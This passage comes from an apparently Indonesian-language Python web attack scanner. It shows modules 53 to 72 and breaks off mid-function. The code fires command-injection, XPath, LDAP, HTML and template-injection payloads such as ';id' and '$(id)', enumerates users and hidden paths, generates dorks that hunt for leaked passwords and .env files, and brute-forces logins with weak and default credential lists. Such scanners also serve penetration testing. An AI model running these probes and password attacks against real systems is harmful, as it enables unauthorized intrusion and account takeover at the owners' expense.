                print(f"  {C.YELLOW}[~]{C.RESET} LDAP wildcard → {url[:65]}  {C.DIM}({size}B){C.RESET}")
    if not found:
        print(f"  {C.DIM}Tidak ada indikasi LDAP injection.{C.RESET}")

# ── Tool 53: XPath Injection ──
XPATH_PAYLOADS = ["' or '1'='1", "' or 1=1 or ''='", "x' or name()='username' or 'x'='y", "') or ('1'='1"]
XPATH_ERRORS = ["xpath","xmldb:exist","org.xmldb","cannot convert","expression must evaluate to nodeset"]

def run_xpathi(target, timeout=5):
    print(f"\n  {C.PURPLE}{C.BOLD}[XPath] XPath Injection Probe → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    found = []
    for param in ["?user=","?name=","?search=","?q=","?id="]:
        for payload in XPATH_PAYLOADS:
            url = target.rstrip("/") + param + requests.utils.quote(payload)
            code, size, final, hdrs, body = probe(url, timeout=timeout)
            if any(e in body.lower() for e in XPATH_ERRORS):
                print(f"  {C.PURPLE}[!]{C.RESET} {C.BOLD}XPath error exposed{C.RESET} → {url[:65]}")
                found.append(url)
                with results_lock:
                    results.append({"url":url,"code":code,"status":"XPATH-ERROR","size":size,"final_url":final,"label":"xpathi"})
                break
    if not found:
        print(f"  {C.DIM}Tidak ada indikasi XPath injection.{C.RESET}")

# ── Tool 54: HTML Injection ──
HTML_PAYLOADS = ["<h1>INJECT</h1>","<b>INJECT</b>","<marquee>INJECT</marquee>","<img src=x>","<br><br><h1>test</h1>"]
HTML_PARAMS = ["?name=","?q=","?search=","?input=","?message=","?text=","?comment="]

def run_htmli(target, timeout=5):
    print(f"\n  {C.ORANGE}{C.BOLD}[HTMLi] HTML Injection Probe → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    found = []
    for param in HTML_PARAMS:
        for payload in HTML_PAYLOADS:
            url = target.rstrip("/") + param + requests.utils.quote(payload)
            code, size, final, hdrs, body = probe(url, timeout=timeout)
            if payload.lower() in body.lower() or "<h1>inject</h1>" in body.lower():
                print(f"  {C.ORANGE}[!]{C.RESET} {C.BOLD}HTML INJECTED{C.RESET} → {url[:65]}")
                found.append(url)
                with results_lock:
                    results.append({"url":url,"code":code,"status":"HTML-INJECTED","size":size,"final_url":final,"label":"htmli"})
                break
    if not found:
        print(f"  {C.DIM}Tidak ada refleksi HTML injection.{C.RESET}")

# ── Tool 55: Command Injection ──
CMDI_PAYLOADS = [
    ";id", "&&id", "|id", "`id`", "$(id)",
    ";whoami", "&&whoami", "|whoami",
    ";sleep 3", "&&sleep 3", "|sleep 3",
    ";echo CMDITESTPWN", "&&echo CMDITESTPWN",
]
CMDI_PARAMS = ["?cmd=","?exec=","?command=","?run=","?ping=","?host=","?ip=","?name="]
CMDI_INDICATORS = ["uid=","root","www-data","CMDITESTPWN","daemon","nobody"]

def run_cmdi(target, timeout=6):
    print(f"\n  {C.RED}{C.BOLD}[CMDi] Command Injection Probe → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    found = []
    for param in CMDI_PARAMS:
        for payload in CMDI_PAYLOADS:
            url = target.rstrip("/") + param + requests.utils.quote(payload)
            t_start = time.time()
            code, size, final, hdrs, body = probe(url, timeout=timeout)
            elapsed = time.time() - t_start
            hits = [i for i in CMDI_INDICATORS if i in body]
            if hits:
                print(f"  {C.RED}[!!!]{C.RESET} {C.BOLD}CMDi TRIGGERED!{C.RESET} → {url[:65]}")
                found.append(url)
                with results_lock:
                    results.append({"url":url,"code":code,"status":f"CMDI: {hits[0]}","size":size,"final_url":final,"label":"cmdi"})
                break
            elif "sleep" in payload and elapsed > 2.5:
                print(f"  {C.YELLOW}[~]{C.RESET} Time-based CMDi? {elapsed:.1f}s → {url[:60]}")
    if not found:
        print(f"  {C.DIM}Tidak ada indikasi command injection.{C.RESET}")

# ── Tool 56: Blind SSTI ──
def run_tpli(target, timeout=8):
    print(f"\n  {C.ORANGE}{C.BOLD}[Blind SSTI] Time-based Template Injection → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    # Jinja2 sleep: {{ ''.__class__.__mro__[1].__subclasses__()[xxx].run... }}
    # Simpler: use arithmetic confirmation
    payloads = [
        ("{{7*7}}",       "49"),
        ("${7*7}",        "49"),
        ("{7*7}",         "49"),
        ("<%= 7*7 %>",    "49"),
        ("{{7*'7'}}",     "7777777"),
        ("@(7*7)",        "49"),
    ]
    params = ["?name=","?title=","?template=","?subject=","?body=","?msg=","?greeting="]
    found = []
    for param in params:
        for payload, expected in payloads:
            url = target.rstrip("/") + param + requests.utils.quote(payload)
            code, size, final, hdrs, body = probe(url, timeout=timeout)
            if expected in body:
                print(f"  {C.RED}[!!!]{C.RESET} {C.BOLD}SSTI BLIND CONFIRMED!{C.RESET}")
                print(f"        Engine hint: {payload} → {expected}")
                print(f"        URL: {url[:70]}")
                found.append(url)
                with results_lock:
                    results.append({"url":url,"code":code,"status":f"BLIND-SSTI: {payload}","size":size,"final_url":final,"label":"tpli"})
                break
    if not found:
        print(f"  {C.DIM}Tidak ada indikasi blind SSTI.{C.RESET}")

# ── Tool 57: Wayback Machine ──
def run_wayback(target, timeout=8):
    print(f"\n  {C.TEAL}{C.BOLD}[WAYBACK] Wayback Machine Recon → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    parsed = urlparse(target if "://" in target else "http://"+target)
    domain = parsed.hostname or target
    try:
        url = f"https://web.archive.org/cdx/search/cdx?url={domain}/*&output=json&limit=30&fl=original,statuscode,timestamp&collapse=urlkey&filter=statuscode:200"
        code, size, final, hdrs, body = probe(url, timeout=timeout)
        if code == 200 and body:
            try:
                data = json.loads(body)
                if len(data) > 1:
                    print(f"  {C.GREEN}[+]{C.RESET} {len(data)-1} URL ditemukan di Wayback Machine\n")
                    for row in data[1:25]:
                        orig, status, ts = row[0], row[1], row[2]
                        ts_fmt = f"{ts[:4]}-{ts[4:6]}-{ts[6:8]}"
                        print(f"  {C.DIM}[{ts_fmt}]{C.RESET} {C.CYAN}{orig[:70]}{C.RESET}")
                        with results_lock:
                            results.append({"url":orig,"code":int(status) if status.isdigit() else 0,"status":f"WAYBACK: {ts_fmt}","size":0,"final_url":orig,"label":"wayback"})
                    if len(data) > 26:
                        print(f"  {C.DIM}  ... dan {len(data)-26} URL lainnya{C.RESET}")
                else:
                    print(f"  {C.DIM}Tidak ada snapshot ditemukan.{C.RESET}")
            except:
                print(f"  {C.DIM}{body[:200]}{C.RESET}")
    except Exception as e:
        print(f"  {C.RED}[!] Error: {e}{C.RESET}")

# ── Tool 58: Certificate Transparency ──
def run_cert_trans(target, timeout=8):
    print(f"\n  {C.GREEN}{C.BOLD}[CERT] Certificate Transparency → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    parsed = urlparse(target if "://" in target else "http://"+target)
    domain = parsed.hostname or target
    # Remove www
    if domain.startswith("www."): domain = domain[4:]
    found_subs = set()
    try:
        url = f"https://crt.sh/?q=%.{domain}&output=json"
        code, size, final, hdrs, body = probe(url, timeout=timeout)
        if code == 200 and body:
            data = json.loads(body)
            for entry in data:
                name = entry.get("name_value","")
                for sub in name.split("\n"):
                    sub = sub.strip().lower().replace("*.","")
                    if domain in sub and sub not in found_subs:
                        found_subs.add(sub)
            if found_subs:
                print(f"  {C.GREEN}[+]{C.RESET} {len(found_subs)} subdomain via cert transparency:\n")
                for sub in sorted(found_subs)[:40]:
                    print(f"    {C.CYAN}→{C.RESET} {sub}")
                    with results_lock:
                        results.append({"url":sub,"code":0,"status":"CERT-SUB","size":0,"final_url":sub,"label":"cert_trans"})
                if len(found_subs) > 40:
                    print(f"    {C.DIM}... dan {len(found_subs)-40} lainnya{C.RESET}")
            else:
                print(f"  {C.DIM}Tidak ada data cert transparency.{C.RESET}")
    except Exception as e:
        print(f"  {C.RED}[!] Error: {e}{C.RESET}")

# ── Tool 59: Favicon Hash ──
def run_favicon_hash(target, timeout=5):
    print(f"\n  {C.YELLOW}{C.BOLD}[FAVICON] Favicon Hash Recon → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    import hashlib, base64 as b64
    favicon_urls = [
        target.rstrip("/") + "/favicon.ico",
        target.rstrip("/") + "/favicon.png",
        target.rstrip("/") + "/apple-touch-icon.png",
    ]
    # Known favicon hashes (shodan-style)
    known_hashes = {
        "1085912081":  "WordPress",
        "-1250474271": "Joomla",
        "116323821":   "Drupal",
        "1791233346":  "Jenkins",
        "1398055326":  "GitLab",
        "-1504291258": "Grafana",
        "708578229":   "phpMyAdmin",
        "999357577":   "Kibana",
    }
    for furl in favicon_urls:
        try:
            r = SESSION.get(furl, timeout=timeout, verify=False)
            if r.status_code == 200 and r.content:
                # MurmurHash-like via simple hash
                b64_favicon = b64.encodebytes(r.content).decode()
                sha = hashlib.md5(r.content).hexdigest()
                size = len(r.content)
                print(f"  {C.GREEN}[✓]{C.RESET} {furl}")
                print(f"       MD5   : {C.YELLOW}{sha}{C.RESET}")
                print(f"       Size  : {C.DIM}{size}B{C.RESET}")
                # Check known
                for h, tech in known_hashes.items():
                    if h in sha:
                        print(f"       Match : {C.RED}{tech}{C.RESET}")
                with results_lock:
                    results.append({"url":furl,"code":200,"status":f"FAVICON: md5={sha}","size":size,"final_url":furl,"label":"favicon_hash"})
                break
        except Exception:
            pass
    else:
        print(f"  {C.DIM}Favicon tidak ditemukan.{C.RESET}")

# ── Tool 60: ASN Lookup ──
def run_asn_lookup(target, timeout=8):
    print(f"\n  {C.BLUE}{C.BOLD}[ASN] ASN & IP Range Lookup → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    parsed = urlparse(target if "://" in target else "http://"+target)
    host = parsed.hostname or target
    try:
        ip = socket.gethostbyname(host)
        print(f"  {C.BOLD}  IP     :{C.RESET} {C.YELLOW}{ip}{C.RESET}")
        code, size, final, hdrs, body = probe(f"https://ipapi.co/{ip}/json/", timeout=timeout)
        if code == 200:
            data = json.loads(body)
            print(f"  {C.BOLD}  ASN    :{C.RESET} {C.CYAN}{data.get('asn','?')}{C.RESET}")
            print(f"  {C.BOLD}  Org    :{C.RESET} {C.DIM}{data.get('org','?')}{C.RESET}")
            print(f"  {C.BOLD}  ISP    :{C.RESET} {C.DIM}{data.get('isp','?')}{C.RESET}")
            print(f"  {C.BOLD}  Country:{C.RESET} {C.DIM}{data.get('country_name','?')}{C.RESET}")
            print(f"  {C.BOLD}  City   :{C.RESET} {C.DIM}{data.get('city','?')}{C.RESET}")
            # Get IP range
        code2, _, _, _, body2 = probe(f"https://api.bgpview.io/ip/{ip}", timeout=timeout)
        if code2 == 200:
            d2 = json.loads(body2)
            prefixes = d2.get("data",{}).get("prefixes",[])
            if prefixes:
                print(f"\n  {C.YELLOW}  IP Ranges:{C.RESET}")
                for p in prefixes[:5]:
                    print(f"    {C.DIM}→ {p.get('prefix','?')}  AS{p.get('asn',{}).get('asn','?')}  {p.get('name','?')}{C.RESET}")
            with results_lock:
                results.append({"url":host,"code":0,"status":f"ASN: {data.get('asn','?')} | {data.get('org','?')}","size":0,"final_url":host,"label":"asn_lookup"})
    except Exception as e:
        print(f"  {C.RED}[!] Error: {e}{C.RESET}")

# ── Tool 61: Banner Grab ──
def run_shodan_grab(target, timeout=5):
    print(f"\n  {C.CYAN}{C.BOLD}[BANNER] Service Banner Grab → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    parsed = urlparse(target if "://" in target else "http://"+target)
    host = parsed.hostname or target
    grab_ports = [(21,"FTP"),(22,"SSH"),(25,"SMTP"),(80,"HTTP"),(110,"POP3"),
                  (143,"IMAP"),(443,"HTTPS"),(3306,"MySQL"),(5432,"PostgreSQL"),
                  (6379,"Redis"),(8080,"HTTP-Alt"),(8443,"HTTPS-Alt")]
    for port, svc in grab_ports:
        try:
            s = socket.socket()
            s.settimeout(timeout)
            if s.connect_ex((host, port)) == 0:
                banner = ""
                try:
                    # Send HTTP request for web ports
                    if port in (80,8080,8000):
                        s.send(b"HEAD / HTTP/1.0\r\nHost: "+host.encode()+b"\r\n\r\n")
                    elif port == 21:
                        pass  # FTP sends banner automatically
                    banner = s.recv(1024).decode(errors="ignore").strip()[:150]
                except: pass
                s.close()
                if banner:
                    print(f"  {C.GREEN}[{port}/{svc}]{C.RESET}")
                    for line in banner.split("\n")[:4]:
                        if line.strip():
                            print(f"    {C.DIM}{line.strip()}{C.RESET}")
                else:
                    print(f"  {C.GREEN}[{port}/{svc}]{C.RESET} {C.DIM}open (no banner){C.RESET}")
                with results_lock:
                    results.append({"url":f"{host}:{port}","code":0,"status":f"BANNER: {svc}","size":0,"final_url":f"{host}:{port}","label":"shodan_grab"})
            s.close()
        except Exception:
            pass

# ── Tool 62: Deep Tech Fingerprint ──
def run_tech_deep(target, timeout=5):
    print(f"\n  {C.PINK}{C.BOLD}[TECH DEEP] Deep Technology Fingerprint → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    code, size, final, hdrs, body = probe(target, timeout=timeout)
    if not body:
        print(f"  {C.RED}[!] Tidak bisa akses target{C.RESET}"); return

    # Detect via various signals
    signals = {}
    body_low = body.lower()
    hdrs_low = {k.lower():v.lower() for k,v in hdrs.items()}

    checks = [
        # (indicator, where, label)
        ("wp-content",          "body",   "WordPress"),
        ("wp-includes",         "body",   "WordPress"),
        ("joomla",              "body",   "Joomla"),
        ("drupal",              "body",   "Drupal"),
        ("shopify",             "body",   "Shopify"),
        ("wix.com",             "body",   "Wix"),
        ("squarespace",         "body",   "Squarespace"),
        ("__next",              "body",   "Next.js"),
        ("__nuxt",              "body",   "Nuxt.js"),
        ("ng-version",          "body",   "Angular"),
        ("react",               "body",   "React"),
        ("vue",                 "body",   "Vue.js"),
        ("jquery",              "body",   "jQuery"),
        ("bootstrap",           "body",   "Bootstrap"),
        ("laravel_session",     "header", "Laravel"),
        ("csrftoken",           "header", "Django"),
        ("phpsessid",           "header", "PHP"),
        ("asp.net_sessionid",   "header", "ASP.NET"),
        ("cloudflare",          "header", "Cloudflare"),
        ("nginx",               "header", "Nginx"),
        ("apache",              "header", "Apache"),
        ("express",             "header", "Express.js"),
        ("x-powered-by",        "header", f"Powered: {hdrs_low.get('x-powered-by','')}"),
        ("server",              "header", f"Server: {hdrs_low.get('server','')}"),
    ]
    for indicator, where, label in checks:
        if where == "body" and indicator in body_low:
            signals[label] = "body"
        elif where == "header":
            for k, v in hdrs_low.items():
                if indicator in k or indicator in v:
                    signals[label] = f"{k}: {v[:40]}"
                    break

    # JS framework detection
    js_files = re.findall(r'src=["\']([^"\']*\.js[^"\']*)["\']', body, re.I)
    for js in js_files[:10]:
        for fw, kw in [("React","react"),("Vue","vue"),("Angular","angular"),
                       ("jQuery","jquery"),("Lodash","lodash"),("Moment","moment")]:
            if kw in js.lower(): signals[fw] = f"js: {js[:40]}"

    print(f"  {C.GREEN}Teknologi Terdeteksi ({len(signals)}):{C.RESET}\n")
    for tech, detail in signals.items():
        if detail and detail not in ("body","header"):
            print(f"  {C.GREEN}  ✓{C.RESET} {C.BOLD}{tech:<22}{C.RESET} {C.DIM}{detail}{C.RESET}")
        else:
            print(f"  {C.GREEN}  ✓{C.RESET} {C.BOLD}{tech}{C.RESET}")
        with results_lock:
            results.append({"url":target,"code":code,"status":f"TECH: {tech}","size":size,"final_url":final,"label":"tech_deep"})

# ── Tool 63: GitHub Dork ──
def run_github_dork(target, timeout=5):
    print(f"\n  {C.DIM}{C.BOLD}[GITHUB] GitHub Dork Generator → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    parsed = urlparse(target if "://" in target else "http://"+target)
    domain = parsed.hostname or target
    brand = domain.split(".")[0] if "." in domain else domain

    dorks = [
        f'"{domain}" password',
        f'"{domain}" api_key',
        f'"{domain}" secret_key',
        f'"{domain}" db_password',
        f'"{brand}" .env',
        f'"{brand}" config.php',
        f'"{brand}" database password',
        f'"{domain}" token',
        f'org:{brand} secret',
        f'"{brand}" credentials',
    ]
    print(f"  {C.YELLOW}{C.BOLD}  GitHub Dork Queries untuk {domain}:{C.RESET}\n")
    for dork in dorks:
        encoded = requests.utils.quote(dork)
        url = f"https://github.com/search?q={encoded}&type=code"
        print(f"  {C.GREEN}  →{C.RESET} {C.DIM}{dork}{C.RESET}")
        print(f"    {C.CYAN}  URL: {url[:80]}{C.RESET}\n")
    print(f"  {C.DIM}  Buka URL di browser untuk lihat hasilnya.{C.RESET}")

# ── Tool 64: Google Dork Generator ──
def run_google_dork(target, timeout=5):
    print(f"\n  {C.BLUE}{C.BOLD}[GOOGLE DORK] Dork Generator → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    parsed = urlparse(target if "://" in target else "http://"+target)
    domain = parsed.hostname or target

    dorks = [
        (f"site:{domain} inurl:admin",          "Admin pages"),
        (f"site:{domain} inurl:login",           "Login pages"),
        (f"site:{domain} filetype:pdf",          "PDF files"),
        (f"site:{domain} filetype:xlsx OR xls",  "Excel files"),
        (f"site:{domain} filetype:sql",          "SQL dumps"),
        (f"site:{domain} filetype:env",          ".env files"),
        (f"site:{domain} intext:password",       "Password in content"),
        (f"site:{domain} inurl:api",             "API endpoints"),
        (f"site:{domain} inurl:backup",          "Backup files"),
        (f"site:{domain} intitle:index of",      "Directory listing"),
        (f'site:{domain} "config.php"',          "Config files"),
        (f'site:{domain} "wp-config"',           "WP Config"),
        (f"site:{domain} inurl:upload",          "Upload endpoints"),
        (f'site:{domain} ext:log',               "Log files"),
        (f'"{domain}" inurl:debug',              "Debug pages"),
    ]
    print(f"  {C.YELLOW}{C.BOLD}  Google Dorks untuk {domain}:{C.RESET}\n")
    for dork, label in dorks:
        encoded = requests.utils.quote(dork)
        url = f"https://www.google.com/search?q={encoded}"
        print(f"  {C.GREEN}  [{label}]{C.RESET}")
        print(f"    {C.DIM}{dork}{C.RESET}")
        print(f"    {C.CYAN}  {url[:80]}{C.RESET}\n")

# ── Tool 65: Username Enumeration ──
def run_user_enum(target, timeout=5):
    print(f"\n  {C.CYAN}{C.BOLD}[USER ENUM] Username Enumeration → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    usernames = ["admin","administrator","root","user","test","guest","demo",
                 "info","support","mail","dev","operator","manager","staff"]
    endpoints = [
        ("/api/users/{u}",    "GET"),
        ("/api/user/{u}",     "GET"),
        ("/users/{u}",        "GET"),
        ("/profile/{u}",      "GET"),
        ("/?author={u}",      "GET"),
        ("/login",            "POST"),
    ]
    found = []
    for ep, method in endpoints[:4]:
        sizes = {}
        for u in usernames[:6]:
            url = target.rstrip("/") + ep.replace("{u}", u)
            code, size, final, hdrs, body = probe(url, timeout=timeout)
            if code and code != 404:
                sizes[u] = (code, size)
        # If sizes differ per username → enum possible
        unique_sizes = set(v[1] for v in sizes.values())
        if len(unique_sizes) > 1:
            print(f"  {C.YELLOW}[!]{C.RESET} Possible enum di {ep}:")
            for u, (code, size) in sizes.items():
                col, _ = status_color(code)
                print(f"    {col}[{code}]{C.RESET} {u:<15} {C.DIM}{size}B{C.RESET}")
            found.append(ep)
            with results_lock:
                results.append({"url":target+ep,"code":0,"status":"USER-ENUM-POSSIBLE","size":0,"final_url":target+ep,"label":"user_enum"})
        else:
            print(f"  {C.DIM}[-] {ep} — ukuran seragam ({list(unique_sizes)[:1]}B){C.RESET}")
    if not found:
        print(f"\n  {C.DIM}Tidak ada indikasi user enumeration.{C.RESET}")

# ── Tool 66: Deep Path Enum ──
DEEP_PATHS = [
    "api","api/v1","api/v2","api/v3","api/internal","api/private","api/admin",
    "api/debug","api/test","api/dev","api/management","api/system",
    "internal","private","hidden","secret","debug","test",
    "backend","frontend","service","services","microservice",
    "health","ping","status","version","info","metrics",
    "admin/api","admin/v1","admin/config","admin/settings","admin/users",
    "manage","management","ops","operations","monitoring",
    "docs","documentation","swagger","redoc","openapi",
    "oauth","oauth2","auth","authentication","authorize",
    "webhook","webhooks","callback","notify","notification",
    "export","import","download","upload","media","assets",
    "cron","jobs","queue","worker","task","tasks",
]

def run_path_enum(target, timeout=5):
    print(f"\n  {C.ORANGE}{C.BOLD}[PATH] Deep Path Enumeration → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    found = []
    total = len(DEEP_PATHS)
    for i, path in enumerate(DEEP_PATHS):
        url = target.rstrip("/") + "/" + path
        code, size, final, hdrs, body = probe(url, timeout=timeout)
        pct = int(((i+1)/total)*35)
        bar = f"{'█'*pct}{'░'*(35-pct)}"
        if code and code not in (404, None):
            col, stat = status_color(code)
            sys.stdout.write("\r\033[K")
            print(f"  {col}[{code}]{C.RESET} {url:<65} {C.DIM}{size}B{C.RESET}")
            found.append(url)
            with results_lock:
                results.append({"url":url,"code":code,"status":"DEEP-PATH","size":size,"final_url":final,"label":"path_enum"})
        sys.stdout.write(f"\r  {C.CYAN}{spinner.next()}{C.RESET} [{C.CYAN}{bar}{C.RESET}] {i+1}/{total}")
        sys.stdout.flush()
    sys.stdout.write("\r\033[K")
    print(f"\n  {C.GREEN}[+]{C.RESET} {len(found)} path ditemukan!")

# ── Tool 67: Extension Fuzzing ──
def run_ext_fuzz(target, timeout=5):
    print(f"\n  {C.TEAL}{C.BOLD}[EXT] Extension Fuzzing → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    code, size, final, hdrs, body = probe(target, timeout=timeout)
    # Cari file dari halaman
    files = re.findall(r'href=["\']([^"\'?#]+)["\']', body or "", re.I)
    base_files = list(set([f.split("?")[0].rsplit(".",1)[0] for f in files
                           if "/" in f and "." in f.rsplit("/",1)[-1]]))[:10]

    extensions = [".bak",".old",".backup",".tmp",".swp","~",".orig",
                  ".copy",".1",".save",".disabled",".off",".bkp",".zip",
                  ".tar.gz",".sql",".log",".txt",".conf",".config",".ini"]
    found = []
    test_bases = base_files[:5] or ["/index","/config","/login","/admin","/app"]
    for base in test_bases:
        for ext in extensions:
            url = target.rstrip("/") + base + ext
            code, size, final, hdrs, body = probe(url, timeout=timeout)
            if code == 200 and size > 0:
                print(f"  {C.RED}[200]{C.RESET} {C.BOLD}{url}{C.RESET}  {C.DIM}{size}B{C.RESET}")
                found.append(url)
                with results_lock:
                    results.append({"url":url,"code":code,"status":f"EXT-FOUND: {ext}","size":size,"final_url":final,"label":"ext_fuzz"})
    if not found:
        print(f"  {C.DIM}Tidak ada file dengan ekstensi sensitif ditemukan.{C.RESET}")
    else:
        print(f"\n  {C.RED}[!] {len(found)} file sensitif ditemukan!{C.RESET}")

# ── Tool 68: API Version Fuzzing ──
def run_api_ver(target, timeout=5):
    print(f"\n  {C.PURPLE}{C.BOLD}[API VER] API Version Fuzzing → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    versions = [f"v{i}" for i in range(1, 11)] + ["v1.0","v2.0","v1beta","v2beta","latest","current","dev","internal"]
    found = []
    for ver in versions:
        for base in ["/api/", "/"]:
            url = target.rstrip("/") + base + ver
            code, size, final, hdrs, body = probe(url, timeout=timeout)
            if code and code not in (404, None):
                col, stat = status_color(code)
                print(f"  {col}[{code}]{C.RESET} {url:<60} {C.DIM}{size}B{C.RESET}")
                found.append(url)
                with results_lock:
                    results.append({"url":url,"code":code,"status":f"API-VER: {ver}","size":size,"final_url":final,"label":"api_ver"})
                break
    if not found:
        print(f"  {C.DIM}Tidak ada versi API yang merespons.{C.RESET}")
    else:
        print(f"\n  {C.GREEN}[+] {len(found)} API version ditemukan!{C.RESET}")

# ── Tool 69: Parameter Mining ──
HIDDEN_PARAMS = [
    "debug","test","dev","admin","internal","secret","key","token","api_key",
    "access_token","auth","password","pass","pwd","user","username","id",
    "uid","user_id","session","sid","role","privilege","superadmin","bypass",
    "verbose","trace","log","show","display","raw","source","callback",
    "redirect","return","next","goto","url","link","target","ref","origin",
    "format","output","type","mode","action","cmd","exec","command","run",
]

def run_param_mine(target, timeout=5):
    print(f"\n  {C.YELLOW}{C.BOLD}[PARAM] Parameter Mining → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    code_base, size_base, _, _, body_base = probe(target, timeout=timeout)
    found = []
    for param in HIDDEN_PARAMS:
        url = target.rstrip("/") + f"?{param}=test"
        code, size, final, hdrs, body = probe(url, timeout=timeout)
        # Cari perbedaan signifikan
        if code != code_base or abs(size-(size_base or 0)) > 100:
            col, stat = status_color(code)
            diff = size - (size_base or 0)
            diff_str = f"+{diff}" if diff > 0 else str(diff)
            print(f"  {col}[{code}]{C.RESET} {C.BOLD}?{param}=test{C.RESET}  {C.YELLOW}size diff: {diff_str}B{C.RESET}")
            found.append(param)
            with results_lock:
                results.append({"url":url,"code":code,"status":f"PARAM-DIFF: {param}","size":size,"final_url":final,"label":"param_mine"})
    if not found:
        print(f"  {C.DIM}Tidak ada parameter tersembunyi ditemukan.{C.RESET}")
    else:
        print(f"\n  {C.YELLOW}[!] {len(found)} parameter menarik ditemukan!{C.RESET}")

# ── Tool 70: Endpoint Fuzzer ──
ENDPOINT_WORDLIST = [
    "ping","health","status","version","info","metrics","debug","test","dev",
    "api","rest","service","data","query","search","get","list","all","fetch",
    "users","user","profile","account","settings","config","admin","manage",
    "login","logout","register","signup","auth","token","refresh","verify",
    "upload","download","export","import","backup","restore","reset","delete",
    "create","add","update","edit","modify","patch","put","post","remove",
    "view","show","display","read","write","execute","run","start","stop",
]

def run_endpoint_fuzz(target, timeout=5):
    print(f"\n  {C.TEAL}{C.BOLD}[FUZZ] Endpoint Fuzzer → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    found = []
    total = len(ENDPOINT_WORDLIST)
    for i, ep in enumerate(ENDPOINT_WORDLIST):
        for prefix in ["", "/api/", "/api/v1/"]:
            url = target.rstrip("/") + prefix + ep
            code, size, final, hdrs, body = probe(url, timeout=timeout)
            if code and code not in (404, None):
                col, stat = status_color(code)
                sys.stdout.write("\r\033[K")
                print(f"  {col}[{code}]{C.RESET} {url:<65} {C.DIM}{size}B{C.RESET}")
                found.append(url)
                with results_lock:
                    results.append({"url":url,"code":code,"status":"ENDPOINT-FOUND","size":size,"final_url":final,"label":"endpoint_fuzz"})
                break
        pct = int(((i+1)/total)*35)
        sys.stdout.write(f"\r  {C.CYAN}{spinner.next()}{C.RESET} [{'█'*pct}{'░'*(35-pct)}] {i+1}/{total}")
        sys.stdout.flush()
    sys.stdout.write("\r\033[K")
    print(f"\n  {C.GREEN}[+]{C.RESET} {len(found)} endpoint ditemukan!")

# ── Tool 71: Weak Password Probe ──
WEAK_PASSWORDS = [
    ("admin","admin"),("admin","password"),("admin","123456"),("admin","admin123"),
    ("admin","pass"),("admin","1234"),("root","root"),("root","toor"),
    ("admin",""),("administrator","admin"),("test","test"),("guest","guest"),
    ("user","user"),("admin","letmein"),("admin","qwerty"),("admin","welcome"),
]

def run_weak_pass(target, timeout=5):
    print(f"\n  {C.RED}{C.BOLD}[WEAK PASS] Weak Password Probe → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    login_endpoints = ["/login","/admin/login","/wp-login.php","/api/login","/auth/login","/signin"]
    found = []
    for ep in login_endpoints:
        url = target.rstrip("/") + ep
        code, _, _, _, body = probe(url, timeout=timeout)
        if code not in (200, 302, 401, 403): continue
        print(f"\n  {C.DIM}  Testing {url}...{C.RESET}")
        for user, passwd in WEAK_PASSWORDS:
            try:
                r = SESSION.post(url, data={"username":user,"password":passwd,
                    "user":user,"pass":passwd,"email":user,"pwd":passwd},
                    timeout=timeout, verify=False, allow_redirects=False)
                success_indicators = ["dashboard","welcome","logout","token","success"]
                fail_indicators = ["invalid","incorrect","wrong","failed","error"]
                body_low = r.text.lower()
                if r.status_code in (200, 302) and any(s in body_low for s in success_indicators):
                    if not any(f in body_low for f in fail_indicators):
                        print(f"  {C.RED}[!!!]{C.RESET} {C.BOLD}LOGIN BERHASIL!{C.RESET} {user}:{passwd}")
                        found.append((url, user, passwd))
                        with results_lock:
                            results.append({"url":url,"code":r.status_code,"status":f"WEAK-CRED: {user}:{passwd}","size":0,"final_url":url,"label":"weak_pass"})
            except Exception:
                pass
    if not found:
        print(f"\n  {C.DIM}Tidak ada kredensial lemah berhasil.{C.RESET}")
    else:
        print(f"\n  {C.RED}[!!!] {len(found)} kredensial lemah ditemukan!{C.RESET}")

# ── Tool 72: Default Credentials ──
DEFAULT_CREDS = [
    ("admin","admin"),("admin","password"),("admin","1234"),("admin",""),
    ("root","root"),("root",""),("guest","guest"),("user","user"),
    ("operator","operator"),("manager","manager"),("test","test"),
    # CMS specific
    ("admin","admin123"),("wp-admin","admin"),("admin","wordpress"),
    # Devices
    ("admin","admin@123"),("admin","Admin1234"),("ubnt","ubnt"),
    ("pi","raspberry"),("cisco","cisco"),("admin","system"),
]

def run_default_cred(target, timeout=5):
    print(f"\n  {C.RED}{C.BOLD}[DEFAULT CRED] Default Credentials Scan → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    found = []
    login_eps = ["/login","/admin","/wp-login.php","/api/login","/auth","/console","/manage"]
    for ep in login_eps:
        url = target.rstrip("/") + ep
        code, _, _, _, _ = probe(url, timeout=timeout)
        if code not in (200, 401, 403): continue
        for user, pwd in DEFAULT_CREDS[:10]:
            try:
                # HTTP Basic Auth
                r = SESSION.get(url, auth=(user, pwd), timeout=timeout, verify=False)
                if r.status_code == 200 and "unauthorized" not in r.text.lower():
                    print(f"  {C.RED}[!!!]{C.RESET} {C.BOLD}DEFAULT CRED WORKS!{C.RESET}")
                    print(f"        URL: {url}  User: {user}  Pass: {pwd}")
                    found.append((url, user, pwd))
                    with results_lock:
